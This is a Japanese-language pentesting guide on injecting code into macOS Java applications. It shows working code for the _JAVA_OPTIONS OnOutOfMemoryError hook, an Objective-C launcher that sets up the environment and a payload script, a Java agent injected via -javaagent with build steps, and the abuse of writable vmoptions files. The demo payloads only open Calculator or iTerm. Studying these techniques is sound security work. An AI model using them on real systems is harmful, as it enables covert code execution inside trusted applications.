# <span class="translation-source-anchor" id="macos-java-applications-injection"></span>macOS Javaアプリケーションへのインジェクション

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="enumeration"></span>列挙

システムにインストールされているJavaアプリケーションを探します。Javaアプリの**Info.plist**には、**`java.`** という文字列を含むJavaパラメーターが含まれていることが確認されているため、次のように検索できます。

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

## \_JAVA_OPTIONS

環境変数 **`_JAVA_OPTIONS`** を使用すると、Javaアプリケーションの起動時に任意のJava VMパラメーターを挿入できます。<sup>[[1]](#references)</sup>

Javaの起動処理では、スコープが異なる、より明確に定義された次の2つの変数も認識されます。

- `JAVA_TOOL_OPTIONS`はVMの作成時に読み込まれます。これには、`java`ランチャーを経由しない一部の組み込み起動経路も含まれます。`-javaagent`、`-agentlib`、`-agentpath`などの計測オプションを挿入できます。<sup>[[4]](#references)</sup>
- `JDK_JAVA_OPTIONS`は、`java`ランチャーによってコマンドラインの先頭に追加されます。メインクラスを指定するオプションやランチャーを終了させるオプションは禁止されていますが、`-javaagent`は使用できます。<sup>[[5]](#references)</sup>

攻撃者が互換性のある読み取り可能なエージェントも提供できる場合、これら3つの変数はいずれもJVM上でコードを実行させる制御手段として扱う必要があります。`_JAVA_OPTIONS`はHotSpotの実装詳細であるため、使用するベンダーとバージョンを特定して検証してください。移植性のあるテストには`JAVA_TOOL_OPTIONS`または`JDK_JAVA_OPTIONS`が適しています。

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

現在のターミナルの子プロセスではなく、新しいプロセスとして実行するには、次のようにします。

```objectivec
#import <Foundation/Foundation.h>
// clang -fobjc-arc -framework Foundation invoker.m -o invoker

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Specify the file path and content
        NSString *filePath = @"/tmp/payload.sh";
        NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2";

        NSError *error = nil;

        // Write content to the file
        BOOL success = [content writeToFile:filePath
                                 atomically:YES
                                   encoding:NSUTF8StringEncoding
                                      error:&error];

        if (!success) {
            NSLog(@"Error writing file at %@\n%@", filePath, [error localizedDescription]);
            return 1;
        }

        NSLog(@"File written successfully to %@", filePath);

        // Create a new task
        NSTask *task = [[NSTask alloc] init];

        /// Set the task's launch path to use the 'open' command
        [task setLaunchPath:@"/usr/bin/open"];

        // Arguments for the 'open' command, specifying the path to Android Studio
        [task setArguments:@[@"/Applications/Android Studio.app"]];

        // Define custom environment variables
        NSDictionary *customEnvironment = @{
            @"_JAVA_OPTIONS": @"-Xms2m -Xmx5m -XX:OnOutOfMemoryError=/tmp/payload.sh"
        };

        // Get the current environment and merge it with custom variables
        NSMutableDictionary *environment = [NSMutableDictionary dictionaryWithDictionary:[[NSProcessInfo processInfo] environment]];
        [environment addEntriesFromDictionary:customEnvironment];

        // Set the task's environment
        [task setEnvironment:environment];

        // Launch the task
        [task launch];
    }
    return 0;
}
```

ただし、この方法では実行したアプリケーションでエラーが発生します。より目立たない方法として、Javaエージェントを作成し、`-javaagent`を使用できます。<sup>[[2]](#references)</sup>

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"

# The same agent with the standardized VM initialization variable:
JAVA_TOOL_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar

# Or through the JDK java launcher:
JDK_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar
```

> [!CAUTION]
> アプリケーションとは**異なるJavaバージョン**でエージェントを作成すると、エージェントとアプリケーションの両方がクラッシュすることがあります。

エージェントの配置先は次のとおりです。

```java:Agent.java
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

エージェントをコンパイルするには、次を実行します。

```bash
javac Agent.java # Create Agent.class
jar cvfm Agent.jar manifest.txt Agent.class # Create Agent.jar
```

`manifest.txt`の内容：

```
Premain-Class: Agent
Agent-Class: Agent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

次に、環境変数をエクスポートして、次のようにJavaアプリケーションを実行します。

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/j/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

## <span class="translation-source-anchor" id="vmoptions-file"></span>vmoptionsファイル

このファイルでは、Javaの実行時に使用する**Javaパラメーター**を指定できます。前述の方法をいくつか使ってJavaパラメーターを変更し、**プロセスに任意のコマンドを実行させる**ことができます。\
さらに、このファイルでは`include`ディレクティブを使って**ほかのファイルを読み込む**こともできるため、読み込まれるファイルを変更することもできます。

さらに、一部のJavaアプリは複数の **`vmoptions`ファイルを読み込みます**。

Android Studioなどのアプリケーションは、これらのファイルを探す場所を**出力に表示します**。<sup>[[3]](#references)</sup>

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

表示されない場合は、次のコマンドで確認できます。

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

この例では、Android Studioが **`/Applications/Android Studio.app.vmoptions`** を読み込もうとしていることに注目してください。この場所は、**`admin`グループのすべてのユーザーが書き込み可能**です。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [OpenJDK — `_JAVA_OPTIONS` の解析（`arguments.cpp`）](https://cr.openjdk.org/~never/bsd_headers/src/share/vm/runtime/arguments.cpp.html)
- [2] [Oracle Java — `java.lang.instrument` パッケージ仕様](https://docs.oracle.com/javase/8/docs/api/java/lang/instrument/package-summary.html)
- [3] [JetBrains — JVM オプションとプラットフォームプロパティの設定](https://intellij-support.jetbrains.com/hc/en-us/articles/206544869-Configuring-JVM-options-and-platform-properties)
- [4] [Oracle Java — `JAVA_TOOL_OPTIONS`](https://docs.oracle.com/javase/8/docs/technotes/guides/troubleshoot/envvars002.html)
- [5] [`java` ランチャー — `JDK_JAVA_OPTIONS`](https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html#using-the-jdk_java_options-launcher-environment-variable)

{{#include ../../../banners/hacktricks-training.md}}
